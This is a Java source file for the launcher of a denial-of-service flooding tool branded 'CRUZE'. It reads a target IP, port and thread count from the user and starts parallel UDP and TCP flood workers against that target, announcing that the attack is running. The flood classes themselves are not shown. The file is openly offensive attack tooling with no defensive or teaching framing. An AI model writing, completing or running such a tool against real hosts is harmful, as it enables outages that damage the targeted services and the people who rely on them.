import java.util.Scanner;
import java.util.concurrent.ExecutorService;
import java.util.concurrent.Executors;

public class Main {
    public static void main(String[] args) {
        String red = "\u001b[31m";
        String green = "\u001b[32m";
        String reset = "\u001b[0m";
        String banner = red +
                " ██████╗██████╗ ██╗   ██╗███████╗███████╗\n" +
                "██╔════╝██╔══██╗██║   ██║╚══███╔╝██╔════╝\n" +
                "██║     ██████╔╝██║   ██║  ███╔╝ █████╗  \n" +
                "██║     ██╔══██╗██║   ██║ ███╔╝  ██╔══╝  \n" +
                "╚██████╗██║  ██║╚██████╔╝███████╗███████╗\n" +
                " ╚═════╝╚═╝  ╚═╝ ╚═════╝ ╚══════╝╚══════╝\n" +
                " Developed by errcruze | HIGH-PERFORMANCE DUAL FLOOD\n" + reset;

        System.out.println(banner);
        Scanner scanner = new Scanner(System.in);

        System.out.print("cruze@root~ Enter IP: ");
        String ip = scanner.nextLine();

        System.out.print("cruze@root~ Enter port: ");
        int port = Integer.parseInt(scanner.nextLine());

        System.out.print("cruze@root~ Enter Threads (per method): ");
        int threadsPerMethod = Integer.parseInt(scanner.nextLine());

        int packetSize = 1400;
        int batchSize = 1000;

        System.out.printf(green + "Flood Started On IP=%s, Port=%d with %d total threads!%n" + reset, ip, port,
                threadsPerMethod * 2);

        ExecutorService executor = Executors.newFixedThreadPool(threadsPerMethod * 2);

        // Launch UDP Flooders
        for (int i = 0; i < threadsPerMethod; i++) {
            executor.submit(new UdpFlood(ip, port, packetSize, batchSize));
        }

        // Launch TCP Flooders
        for (int i = 0; i < threadsPerMethod; i++) {
            executor.submit(new TcpFlood(ip, port, packetSize));
        }

        executor.shutdown();
        System.out.println(red + "CRUZE DUAL-METHOD ATTACK IS RUNNING..." + reset);
    }
}
